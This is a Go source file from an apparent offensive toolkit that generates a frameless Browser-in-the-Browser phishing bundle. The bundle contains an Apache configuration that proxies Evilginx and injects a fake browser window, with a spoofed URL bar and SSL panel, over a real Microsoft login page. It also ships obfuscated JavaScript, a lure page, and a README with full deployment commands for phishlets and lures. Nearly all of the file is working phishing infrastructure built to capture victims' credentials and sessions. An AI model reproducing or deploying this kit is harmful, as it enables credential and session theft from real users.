package webweapon

// Frameless BITB deployment bundle.
//
// PORTED FROM waelmas/frameless-bitb (BSD-3-Clause). This mode is fundamentally
// different from the iframe one and cannot be a single HTML file, so be clear about
// what it is: a set of Apache configuration and asset files that you install on a
// Linux host running Apache in FRONT of Evilginx. Apache's mod_substitute rewrites the
// proxied login page on the fly — injecting the fake-window markup, CSS and JS beside
// the real content — and the real content is then MOVED into the window with CSS and a
// Shadow DOM instead of being framed.
//
// WHY IT EXISTS: Microsoft, Google and every other serious IdP ship framebusters and
// X-Frame-Options, so the classic iframe BITB renders an empty window against them.
// Without an iframe there is nothing for a framebuster to detect.
//
// WHAT THIS GENERATOR DOES AND DOES NOT DO. It produces the configuration and the
// assets, parameterised for the operator's domain, chrome, colour scheme, language and
// spoofed URL. It does NOT install Apache, enable the eleven required modules, obtain
// certificates, run Evilginx or load a phishlet. Those steps are in the README it
// emits, taken from upstream's instructions. Nothing in this mode is exercised
// end-to-end by this project's tests: the generated Apache configuration IS validated
// with a real `httpd -t` (see bitb_frameless_test.go), and the generated JavaScript IS
// parsed by node, but "the BITB appears over a proxied Microsoft login" is not
// something this repository can assert, and the E2E log says so.

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"fmt"
	"html"
	"net/url"
	"strings"
	"time"
)

// Defaults for the frameless deployment.
const (
	// DefaultUpstream is where Evilginx listens once its https_port is moved off 443
	// to make room for Apache — upstream's instruction, kept.
	DefaultUpstream = "https://127.0.0.1:8443/"
	// DefaultContentSelector is the element of the PROXIED page that gets moved into
	// the fake window. `.win-scroll` is correct for the Microsoft/O365 phishlet
	// upstream ships and WRONG for anything else — this is the single most
	// phishlet-specific value in the whole bundle.
	DefaultContentSelector = ".win-scroll"
)

// BITBBundle builds the frameless deployment as a tar.gz.
func BITBBundle(o BITBOptions) ([]byte, error) {
	u, err := parseTarget(o.TargetURL)
	if err != nil {
		return nil, err
	}
	domain := strings.TrimSpace(o.FramelessDomain)
	if domain == "" {
		return nil, fmt.Errorf("frameless mode needs the domain Apache will serve " +
			"(the phishing domain, e.g. fake.com) — it goes into the vhost and the certificate paths")
	}
	if strings.Contains(domain, "/") || strings.Contains(domain, " ") {
		return nil, fmt.Errorf("frameless domain %q should be a bare hostname, not a URL", domain)
	}
	upstream := firstNonEmpty(o.Upstream, DefaultUpstream)
	if _, err := url.Parse(upstream); err != nil {
		return nil, fmt.Errorf("upstream %q: %w", upstream, err)
	}
	selector := firstNonEmpty(o.ContentSelector, DefaultContentSelector)

	ck := resolveChromeKind(o.Chrome)
	ct := chromeThemes[ck]
	pal, darkBlock := ct.resolve(o.ChromeMode)
	loc := LocaleFor(o.Lang)
	title := firstNonEmpty(o.WindowTitle, defaultWindowTitle(u, loc))

	// framelessExtraCSS is a template: the proxied page's content selector is the
	// operator's, so it has to be rendered rather than concatenated. Concatenating it
	// shipped a literal "{{sel}}" into the stylesheet, which is exactly the class of
	// bug render() errors on — so route it through render().
	extra, err := render(framelessExtraCSS, map[string]string{"sel": selector})
	if err != nil {
		return nil, err
	}
	// The chrome font goes on #pop-window via the shared CSS, NOT on body: body here is
	// the PROXIED page's body, and restyling it would change the real login page's font
	// — a visible break for a trick that lives or dies on looking untouched.
	shared, err := render(bitbSharedCSS, map[string]string{"font": ct.Font})
	if err != nil {
		return nil, err
	}
	css := ":root{" + pal.vars() + "}\n" + darkBlock + "\n" + shared + ct.KindCSS + extra
	js, err := framelessJS(o, u, ck, title, loc, selector)
	if err != nil {
		return nil, err
	}
	subs, err := framelessSubs(o, u, title, loc, ck)
	if err != nil {
		return nil, err
	}
	landing, err := lureHTML(o, loc)
	if err != nil {
		return nil, err
	}

	files := []bundleFile{
		{"README.txt", framelessReadme(domain, upstream, selector, ck, u)},
		{"apache-configs/000-default.conf", framelessVhost(domain, upstream)},
		{"custom-subs/bitb.conf", subs},
		{"secondary/bitb.css", css},
		{"secondary/bitb.js", js},
		{"primary/index.html", "<!DOCTYPE html>\n<html lang=\"" + loc.Code + "\">\n<head><meta charset=\"UTF-8\">\n" +
			"<title>" + html.EscapeString(loc.BITBPortalTitle) + "</title></head>\n<body>\n" + landing + "\n</body>\n</html>\n"},
	}
	return tarGz(files)
}

type bundleFile struct {
	name string
	body string
}

// tarGz writes the bundle. Timestamps are fixed to the Unix epoch so two builds of the
// same options are byte-identical — a build you cannot reproduce is one you cannot
// diff against what you actually deployed.
func tarGz(files []bundleFile) ([]byte, error) {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	for _, f := range files {
		h := &tar.Header{
			Name: "bitb-frameless/" + f.name,
			Mode: 0o644,
			Size: int64(len(f.body)),
			// A fixed mtime, not time.Now(): reproducible output.
			ModTime: time.Unix(0, 0).UTC(),
			Format:  tar.FormatPAX,
		}
		if err := tw.WriteHeader(h); err != nil {
			return nil, err
		}
		if _, err := tw.Write([]byte(f.body)); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// framelessExtraCSS is what the frameless mode needs beyond the shared window CSS: the
// proxied content is a FOREIGN element, so it is positioned rather than framed, and the
// landing page lives in a Shadow DOM host that must cover the viewport.
const framelessExtraCSS = `
  /* The proxied page's own content element, moved into the fake window. */
  {{sel}}{position:fixed!important;overflow-y:auto;z-index:9998;pointer-events:auto!important;display:none}
  {{sel}}.bitb-open{display:block!important}
  /* Shadow-DOM host for the landing page, behind everything. */
  #primary{position:fixed;inset:0;width:100%;height:100%;background:#eef0f3;z-index:999;pointer-events:auto}
  #pop-window,#pop-shell{z-index:9999}
  #pop-shell{z-index:1000}
`

// framelessVhost renders the Apache vhost. Upstream's file with three changes, each
// deliberate:
//
//  1. ONE substitution include, not two with a "uncomment the one you want" comment.
//     The build already knows the chrome, so there is nothing to uncomment and nothing
//     to forget — that comment is how you end up serving a macOS window to Windows.
//  2. The base-domain vhost serves the landing page directly instead of a separate
//     /var/www/home, because this bundle ships one landing page, not two.
//  3. A port-80 vhost that redirects to https, because a lure link that works on http
//     shows the victim a browser warning before they ever see the fake window.
func framelessVhost(domain, upstream string) string {
	return `# LOCATION: /etc/apache2/sites-available/000-default.conf
#
# Generated by Raccoon's Den — BITB builder, frameless mode.
# Ported from waelmas/frameless-bitb (BSD-3-Clause).

Define certsPathDir /etc/ssl/localcerts/
Define domain ` + domain + `
Define upstream ` + strings.TrimSuffix(upstream, "/") + `/

# http → https. A lure link that resolves over plain http shows the victim a browser
# warning before the fake window ever renders.
<VirtualHost *:80>
    ServerName ${domain}
    ServerAlias *.${domain}
    RewriteEngine On
    RewriteRule ^/?(.*) https://%{HTTP_HOST}/$1 [R=301,L]
</VirtualHost>

<VirtualHost *:443>
    ServerName subdomains.${domain}
    ServerAlias *.${domain}
    SSLEngine on
    SSLProxyEngine On
    SSLProxyVerify none
    SSLProxyCheckPeerCN off
    SSLProxyCheckPeerName off
    SSLProxyCheckPeerExpire off
    SSLCertificateFile ${certsPathDir}${domain}/fullchain.pem
    SSLCertificateKeyFile ${certsPathDir}${domain}/privkey.pem
    ProxyPreserveHost On

    Alias /primary /var/www/primary
    <Directory /var/www/primary>
        Options FollowSymLinks
        AllowOverride None
        Require all granted
    </Directory>
    ProxyPass /primary !

    Alias /secondary /var/www/secondary
    <Directory /var/www/secondary>
        Options FollowSymLinks
        AllowOverride None
        Require all granted
    </Directory>
    ProxyPass /secondary !

    # Everything else goes to Evilginx. Its https_port must be moved off 443 first.
    ProxyPass / ${upstream}
    ProxyPassReverse / ${upstream}

    # mod_substitute only sees uncompressed bodies, hence INFLATE before and DEFLATE after.
    SetOutputFilter INFLATE;SUBSTITUTE;DEFLATE

    # Inject everywhere except our own asset paths and the bare root.
    <LocationMatch "^/(?!secondary|primary|($|\?))">
        Include /etc/apache2/custom-subs/bitb.conf
    </LocationMatch>

    # On the bare root, only inject for the lure's own entry parameter, so a casual
    # visitor to the domain gets the landing page without the window.
    <LocationMatch "^/$">
        <If "%{QUERY_STRING} =~ /auth=2/">
            Include /etc/apache2/custom-subs/bitb.conf
        </If>
    </LocationMatch>

    # Caching keeps the window from flickering across the login flow's redirects.
    <IfModule mod_headers.c>
        <FilesMatch ".+">
            Header set Cache-Control "max-age=3600, public"
        </FilesMatch>
    </IfModule>

    ErrorLog ${APACHE_LOG_DIR}/error.log
    CustomLog ${APACHE_LOG_DIR}/access_bitb.log "%h \"%r\" \"%{Referer}i\" \"%{User-Agent}i\""
</VirtualHost>

# The base domain serves the landing page itself.
<VirtualHost *:443>
    ServerName ${domain}
    SSLEngine on
    SSLCertificateFile ${certsPathDir}${domain}/fullchain.pem
    SSLCertificateKeyFile ${certsPathDir}${domain}/privkey.pem

    DocumentRoot /var/www/primary
    <Directory /var/www/primary>
        Options FollowSymLinks
        AllowOverride None
        Require all granted
    </Directory>

    ErrorLog ${APACHE_LOG_DIR}/error.log
    CustomLog ${APACHE_LOG_DIR}/access_bitb.log "%h \"%r\" \"%{Referer}i\" \"%{User-Agent}i\""
</VirtualHost>
`
}

// framelessSubs renders the mod_substitute rules: the CSS/JS injection into </head> and
// the window markup into <body. The markup is the SAME DOM as the iframe mode's, which
// is the point of keeping upstream's ids.
func framelessSubs(o BITBOptions, u *url.URL, title string, loc Locale, ck ChromeKind) (string, error) {
	window, err := framelessWindowMarkup(o, u, title, loc, ck)
	if err != nil {
		return "", err
	}
	// Apache line-continues with a trailing backslash, so every embedded newline in
	// the markup has to become one — and no attribute may contain a bare `"` because
	// the Substitute pattern is double-quoted. The markup uses single quotes
	// throughout for exactly that reason.
	if strings.Contains(window, `"`) {
		return "", fmt.Errorf("internal: frameless window markup contains a double quote, " +
			"which would terminate the Substitute pattern")
	}
	esc := strings.ReplaceAll(window, "\n", " \\\n    ")

	return `# LOCATION: /etc/apache2/custom-subs/bitb.conf
#
# Generated by Raccoon's Den — BITB builder, frameless mode (` + string(ck) + `).
# Ported from waelmas/frameless-bitb (BSD-3-Clause).
#
# NOTE ON QUOTING: Substitute patterns are double-quoted, so the injected markup uses
# single quotes exclusively. The generator refuses to emit a double quote here rather
# than producing a config that fails to parse at the worst possible moment.

SetEnvIf Request_URI ".*" ORIGINAL_CONTENT=$0

# Assets. No jQuery: upstream injects it from ajax.googleapis.com, which is an outbound
# request from the phishing page to a third party on every single load.
Substitute "s|</head>|<link rel='stylesheet' href='/secondary/bitb.css'><script src='/secondary/bitb.js'></script></head>|ni"

# The fake window, injected beside the original content.
Substitute "s|<body|` + esc + `\
    <body|ni"
`, nil
}

// framelessWindowMarkup is the injected DOM. Single-quoted attributes only (see
// framelessSubs), and the strings go through the same obfuscation as the iframe mode so
// the two artifacts are consistent.
func framelessWindowMarkup(o BITBOptions, u *url.URL, title string, loc Locale, ck ChromeKind) (string, error) {
	mk := bitbMarkup(o.Obfuscate, bitbValues(u, title, loc))
	ctl := `<div id='pop-control-min'>` + sq(icoMinimize) + `</div>
       <div id='pop-control-max'>` + sq(icoMaximize) + `</div>
       <div id='pop-control-esc'>` + sq(icoClose) + `</div>`
	logoThenTitle := `<span id='pop-logo'>` + sq(icoGlobe) + `</span>
     <span id='pop-title-text'>` + sqText(mk["title"]) + `</span>
     <div class='pop-control-btns'>` + ctl + `</div>`
	if ck == ChromeMac {
		logoThenTitle = `<div class='pop-control-btns'>` + ctl + `</div>
     <span id='pop-logo'>` + sq(icoGlobe) + `</span>
     <span id='pop-title-text'>` + sqText(mk["title"]) + `</span>`
	}
	return `<div id='primary'></div>
  <div id='pop-shell'></div>
  <div id='pop-window'>
   <div id='pop-head'>
    <div id='pop-title-bar' class='pop-title-bar'>
     ` + logoThenTitle + `
    </div>
    <div id='pop-uri-bar'>
     <div id='pop-ssl-icon'>` + sq(icoSSL) + `</div>
     <span id='pop-uri-prefix'>` + sqText(mk["pre"]) + `</span><span id='pop-uri-host'>` + sqText(mk["host"]) + `</span><span id='pop-uri-path'>` + sqText(mk["path"]) + `</span>
    </div>
   </div>
   <div id='pop-ssl'>
    <div id='pop-ssl-container'>
     <div id='pop-ssl-head'>
      <div id='pop-ssl-head-title'>` + sqText(mk["host"]) + `</div>
      <div id='pop-ssl-head-esc'>` + sq(icoClose) + `</div>
     </div>
     <div id='pop-ssl-body'>
      <div class='pop-ssl-row'><div class='pop-ssl-row-left'><div class='pop-ssl-row-pre'>` + sq(icoSSL) + `</div><div id='pop-ssl-text-1' class='pop-ssl-row-text'>` + sqText(mk["s1"]) + `</div></div><div class='pop-ssl-row-post'>` + sq(icoChevron) + `</div></div>
      <div class='pop-ssl-row'><div class='pop-ssl-row-left'><div class='pop-ssl-row-pre'>` + sq(icoCookie) + `</div><div id='pop-ssl-text-2' class='pop-ssl-row-text'>` + sqText(mk["s2"]) + `</div></div><div class='pop-ssl-row-post'>` + sq(icoChevron) + `</div></div>
      <div class='pop-ssl-row'><div class='pop-ssl-row-left'><div class='pop-ssl-row-pre'>` + sq(icoGear) + `</div><div id='pop-ssl-text-3' class='pop-ssl-row-text'>` + sqText(mk["s3"]) + `</div></div><div class='pop-ssl-row-post'>` + sq(icoNewTab) + `</div></div>
     </div>
    </div>
   </div>
  </div>`, nil
}

// sq converts the inline SVGs' double-quoted attributes to single quotes for the
// Apache-injected markup.
func sq(svg string) string { return strings.ReplaceAll(svg, `"`, `'`) }

// sqText escapes text for single-quoted-attribute markup: HTML-escape, then make sure
// no raw double quote survives into the Substitute pattern.
func sqText(s string) string {
	return strings.ReplaceAll(html.EscapeString(s), `"`, "&quot;")
}

// framelessJS is the frameless behaviour. Upstream's script.js reimplemented without
// jQuery, keeping its three load-bearing ideas:
//
//   - the landing page goes into a SHADOW ROOT, so its CSS cannot leak into the proxied
//     page and the proxied page's CSS cannot wreck it,
//   - window position survives navigation via localStorage, because the login flow
//     redirects between pages and the window must not jump,
//   - a MutationObserver re-applies the positioning when the proxied page re-mounts its
//     content element (upstream's issue #4: branded Microsoft pages do this, and without
//     the observer the victim sees a white window).
//
// Placeholders: {{sel}} {{landing}} {{obf_decoder}} {{obf_strings}} {{head_h}}
// {{done_path}} {{auto_chrome}}
const framelessBehaviour = `(function(){
var SEL={{sel}}, HEAD={{head_h}}, DONE={{done_path}};
var W=660,H=600,WMAX=900,HMAX=600;
{{obf_decoder}}
{{obf_strings}}

function q(s){return document.querySelector(s);}
function win(){return document.getElementById('pop-window');}
function shell(){return document.getElementById('pop-shell');}
function content(){return q(SEL);}

function paint(){
  var set=function(id,v){var e=document.getElementById(id);if(e&&v){e.textContent=v;}};
  set('pop-uri-prefix',S.pre);set('pop-uri-host',S.host);set('pop-uri-path',S.path);
  set('pop-title-text',S.title);set('pop-ssl-head-title',S.host);
  set('pop-ssl-text-1',S.s1);set('pop-ssl-text-2',S.s2);set('pop-ssl-text-3',S.s3);
  if(S.title){try{document.title=S.title;}catch(e){}}
}

function place(left,top,w,h){
  var s=function(el,o){if(!el){return;}for(var k in o){el.style.setProperty(k,o[k],'important');}};
  s(win(),{width:w+'px',height:h+'px',left:left+'px',top:top+'px'});
  s(shell(),{width:w+'px',height:h+'px',left:left+'px',top:top+'px'});
  s(content(),{width:w+'px',height:(h-HEAD)+'px',left:left+'px',top:(top+HEAD)+'px'});
}

function stored(){
  try{return JSON.parse(localStorage.getItem('bitb-pos')||'null');}catch(e){return null;}
}
function store(p){try{localStorage.setItem('bitb-pos',JSON.stringify(p));}catch(e){}}

function apply(){
  var p=stored();
  if(p&&p.w){place(p.left,p.top,p.w,p.h);return;}
  var w=W,h=H;
  place(Math.max(0,Math.round((window.innerWidth-w)/2)),
        Math.max(0,Math.round((window.innerHeight-h)/2)),w,h);
}

function open(){
  paint();
  var wn=win(),sh=shell(),ct=content();
  if(wn){wn.style.display='block';}
  if(sh){sh.style.display='block';}
  if(ct){ct.classList.add('bitb-open');}
  apply();
  try{localStorage.setItem('bitb-open','1');}catch(e){}
}

function close(){
  var wn=win(),sh=shell(),ct=content();
  if(wn){wn.style.display='none';}
  if(sh){sh.style.display='none';}
  if(ct){ct.classList.remove('bitb-open');ct.style.display='none';}
  var p=document.getElementById('pop-ssl');if(p){p.classList.remove('visible');}
  var i=document.getElementById('pop-ssl-icon');if(i){i.classList.remove('visible');}
  try{localStorage.removeItem('bitb-open');localStorage.removeItem('bitb-pos');}catch(e){}
}

function toggleMax(){
  var r=win().getBoundingClientRect();
  var big=Math.round(r.width)>=WMAX;
  var w=big?W:WMAX,h=big?H:HMAX;
  place(Math.round(r.left),Math.round(r.top),w,h);
  store({left:Math.round(r.left),top:Math.round(r.top),w:w,h:h});
}

function toggleSSL(){
  var p=document.getElementById('pop-ssl'),i=document.getElementById('pop-ssl-icon');
  if(!p){return;}
  if(p.classList.contains('visible')){p.classList.remove('visible');if(i){i.classList.remove('visible');}}
  else{p.classList.add('visible');if(i){i.classList.add('visible');}}
}

function drag(){
  var bar=document.getElementById('pop-title-bar');
  if(!bar){return;}
  bar.addEventListener('mousedown',function(e){
    if(e.target.closest&&e.target.closest('.pop-control-btns')){return;}
    var r=win().getBoundingClientRect();
    var dx=e.clientX-r.left,dy=e.clientY-r.top,w=r.width,h=r.height;
    var move=function(ev){place(ev.clientX-dx,ev.clientY-dy,w,h);};
    var up=function(){
      document.removeEventListener('mousemove',move);document.removeEventListener('mouseup',up);
      var rr=win().getBoundingClientRect();
      store({left:Math.round(rr.left),top:Math.round(rr.top),w:Math.round(rr.width),h:Math.round(rr.height)});
    };
    document.addEventListener('mousemove',move);document.addEventListener('mouseup',up);
    e.preventDefault();
  });
  bar.addEventListener('dblclick',toggleMax);
}

// The landing page in a shadow root: its CSS cannot leak into the proxied page and the
// proxied page's CSS cannot wreck it. Upstream's key trick, kept.
function landing(){
  var host=document.getElementById('primary');
  if(!host||host.shadowRoot){return;}
  var root=host.attachShadow({mode:'open'});
  root.innerHTML={{landing}};
  var t=root.getElementById?root.getElementById('bitb-trigger'):root.querySelector('#bitb-trigger');
  if(t){t.addEventListener('click',open);}
}

// Re-mounting fix (upstream issue #4): branded Microsoft pages re-create their content
// element, and without this the victim is left looking at an empty window.
function observe(){
  var mo=new MutationObserver(function(){
    var ct=content();
    if(!ct){return;}
    var wasOpen=false;
    try{wasOpen=localStorage.getItem('bitb-open')==='1';}catch(e){}
    if(wasOpen&&!ct.classList.contains('bitb-open')){open();}
  });
  mo.observe(document.body,{childList:true,subtree:true,attributes:true,attributeFilter:['class']});
}

function init(){
  landing();
  var on=function(id,fn){var e=document.getElementById(id);if(e){e.addEventListener('click',fn);}};
  on('pop-control-esc',close);
  on('pop-control-min',close);
  on('pop-control-max',toggleMax);
  on('pop-ssl-icon',toggleSSL);
  on('pop-ssl-head-esc',toggleSSL);
  drag();
  observe();
  window.addEventListener('resize',apply);
  {{auto_chrome}}
  // Reopen across the login flow's redirects, and stop once the flow reached its
  // final page — otherwise the window would sit on top of the post-auth redirect.
  var wasOpen=false;
  try{wasOpen=localStorage.getItem('bitb-open')==='1';}catch(e){}
  if(DONE&&window.location.pathname===DONE){close();}
  else if(wasOpen){open();}
}
window.bitbOpen=open;
if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',init);}else{init();}
})();`

func framelessJS(o BITBOptions, u *url.URL, ck ChromeKind, title string, loc Locale, selector string) (string, error) {
	autoSwap := ""
	if ChromeKind(normLower(string(o.Chrome))) == ChromeAuto {
		mac := chromeThemes[ChromeMac]
		macPal, macDark := mac.resolve(o.ChromeMode)
		css := ":root{" + macPal.vars() + "}body{font-family:" + mac.Font + "}" + mac.KindCSS + macDark
		var err error
		autoSwap, err = render(bitbAutoChromeJS, map[string]string{"mac_css": jsString(css)})
		if err != nil {
			return "", err
		}
	}
	dec, strs := bitbStrings(o.Obfuscate, bitbValues(u, title, loc))
	landing, err := lureHTML(o, loc)
	if err != nil {
		return "", err
	}
	return render(framelessBehaviour, map[string]string{
		"sel":         jsString(selector),
		"landing":     jsString(landing),
		"obf_decoder": dec,
		"obf_strings": strs,
		"head_h":      fmt.Sprintf("%d", headHeight(ck)),
		"done_path":   jsString(o.DonePath),
		"auto_chrome": autoSwap,
	})
}

// framelessReadme is the install guide. It is deliberately explicit about what this
// bundle does NOT do, because the gap between "generated the config" and "a BITB over a
// live Microsoft login" is several hours of setup that no generator can shortcut.
func framelessReadme(domain, upstream, selector string, ck ChromeKind, u *url.URL) string {
	return `Raccoon's Den — BITB builder, FRAMELESS mode
===========================================
Ported from waelmas/frameless-bitb (BSD-3-Clause). Original technique: @mrd0x.

WHAT THIS IS
  Apache sits in front of Evilginx and rewrites the proxied login page on the fly,
  injecting a fake browser window beside the real content and then MOVING that content
  into the window with CSS. There is no iframe, so framebusters have nothing to break —
  which is the whole reason this mode exists.

WHAT THIS BUNDLE IS NOT
  It is configuration and assets. It does not install Apache, enable its modules,
  obtain certificates, run Evilginx or load a phishlet. Everything below is manual.
  Budget an hour the first time.

THIS BUILD
  Phishing domain .......... ` + domain + `
  Spoofed URL in the bar ... ` + u.String() + `
  Window chrome ............ ` + string(ck) + `
  Evilginx upstream ........ ` + upstream + `
  Proxied content selector . ` + selector + `

  >> THE SELECTOR IS THE ONE VALUE THAT WILL BREAK THIS. It names the element of the
  >> PROXIED page that gets moved into the window. "` + DefaultContentSelector + `" is right for the
  >> Microsoft/O365 phishlet and wrong for everything else. If the window opens empty,
  >> this is why: open the real login page, find the element that wraps the form, and
  >> rebuild with that selector.

INSTALL
  1. Evilginx: move it off 443 so Apache can have it.
       ~/.evilginx/config.json  ->  "https_port": 8443
  2. Apache modules:
       sudo a2enmod proxy proxy_http proxy_balancer lbmethod_byrequests env include \
                    setenvif ssl cache substitute headers rewrite
       sudo a2ensite default-ssl
       sudo a2dismod access_compat
  3. Files:
       sudo mkdir -p /var/www/primary /var/www/secondary /etc/apache2/custom-subs
       sudo cp secondary/*          /var/www/secondary/
       sudo cp primary/index.html   /var/www/primary/
       sudo cp custom-subs/bitb.conf /etc/apache2/custom-subs/
       sudo cp apache-configs/000-default.conf /etc/apache2/sites-enabled/000-default.conf
  4. Certificates at /etc/ssl/localcerts/` + domain + `/{fullchain,privkey}.pem
     (Let's Encrypt for a real engagement; self-signed only for a lab, where you must
     also trust the CA on the test machine or the victim sees a TLS warning first.)
  5. sudo apache2ctl configtest && sudo systemctl restart apache2
  6. Evilginx: blacklist noadd   <- REQUIRED. Every request now arrives from Apache,
     so without this Evilginx blacklists your own proxy and the lure dies.
  7. phishlets hostname <phishlet> ` + domain + ` ; phishlets enable <phishlet> ;
     lures create <phishlet> ; lures get-url 0

THE ENTRY PARAMETER
  The vhost only injects on the bare root when the query string contains auth=2, so
  https://` + domain + `/ shows the landing page alone and https://` + domain + `/?auth=2
  opens with the window. Change the condition in 000-default.conf if you want a
  different trigger.

HONEST LIMITS
  * This bundle was generated and its Apache config and JavaScript were syntax-checked,
    but the full chain (Apache + Evilginx + a live phishlet + the window over a real
    proxied login) is NOT exercised by the generator's tests. Verify it in a lab
    against your own tenant before you use it anywhere.
  * The injected markup leaves a content fingerprint: a Microsoft login page whose HTML
    contains ids like pop-window / pop-uri-host did not come from Microsoft. A defender
    with response-body inspection can match on that; see the paired Sigma rules.
  * Evilginx is itself heavily fingerprinted (TLS/JARM, header order, known phishlet
    paths). This changes what the page LOOKS like, not what the proxy looks like.
  * Apache's mod_substitute needs an uncompressed body, so INFLATE/DEFLATE run on every
    response. Expect measurable latency on large pages.
`
}
